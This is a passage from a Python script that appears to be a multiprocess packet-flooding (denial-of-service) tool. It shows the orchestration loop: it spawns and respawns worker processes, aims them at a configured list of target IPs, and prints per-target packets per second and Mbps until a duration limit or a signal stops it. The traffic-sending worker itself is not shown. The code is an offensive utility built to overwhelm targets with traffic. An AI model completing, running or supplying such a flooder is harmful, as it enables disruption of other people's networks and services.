    totals = {ip: 0 for ip in cfg['targets']}
    start = time.time()
    last = time.time()

    def boot(idx):
        pr = mp.Process(target=worker_main, args=(cfg, stop, shared, idx),
                        daemon=True)
        pr.start(); procs.append(pr)

    print(style.GREEN + "[+]" + style.RESET + " starting %d processes..."
          % cfg['procs'])
    for i in range(cfg['procs']):
        boot(i)

    def shutdown(*_):
        if shutting[0]:
            return
        shutting[0] = True
        stop.set()
        for pr in procs:
            pr.join(timeout=2)
            if pr.is_alive():
                try:
                    pr.terminate()
                except Exception:
                    pass
        print("\n" + style.RED + "[!]" + style.RESET +
              " stopped after %.1fs" % (time.time() - start))
        for ip in totals:
            print("    %s -> %s" % (ip, human(totals[ip])))
        print(style.CYAN + "[*] TOTAL: " + style.RESET +
              human(sum(totals.values())))
        if logf:
            try:
                logf.close()
            except OSError:
                pass
        sys.exit(0)

    signal.signal(signal.SIGINT, shutdown)
    if hasattr(signal, 'SIGTERM'):
        signal.signal(signal.SIGTERM, shutdown)

    per_t = cfg['threads']
    while True:
        time.sleep(0.25)
        now = time.time()
        if now - last >= STATS_INTERVAL:
            dt = now - last
            last = now
            procs[:] = [p for p in procs if p.is_alive()]
            while not shutting[0] and cfg['respawn'] and len(procs) < cfg['procs']:
                boot(len(procs))

            grand = 0
            for ti, ip in enumerate(cfg['targets']):
                d = 0
                lo = ti * per_t
                hi = lo + per_t
                for pi in range(cfg['procs']):
                    off = pi * per_t * len(cfg['targets'])
                    for s in range(lo, hi):
                        d += shared[off + s]
                if d:
                    grand += d
                    pps = d / dt
                    mbps = d * (cfg['size'] + 28) * 8 / (dt * 1e6)
                    totals[ip] += d
                    if cfg['stats_json']:
                        print('{"t":%.0f,"target":"%s","pps":%.0f,'
                              '"mbps":%.3f,"tx":%d}'
                              % (now, ip, pps, mbps, totals[ip]))
                    else:
                        print(style.GREEN + "[>>] " + style.RESET +
                              "%s | %.0f pps | %.2f Mbps | tx=%s"
                              % (ip, pps, mbps, human(totals[ip])))
                    if logf:
                        try:
                            logf.write("%.0f,%s,%.0f,%.3f\n"
                                       % (now, ip, pps, mbps))
                        except OSError:
                            pass
            if not cfg['stats_json']:
                print(style.BLUE + "[==]" + style.RESET +
                      " TOTAL %.2f Mbps | procs=%d/%d | %s"
                      % (grand * (cfg['size'] + 28) * 8 / (dt * 1e6),
                         len(procs), cfg['procs'], mode))

        if cfg['duration'] and time.time() - start >= cfg['duration']:
            shutdown()


if __name__ == '__main__':
    main()
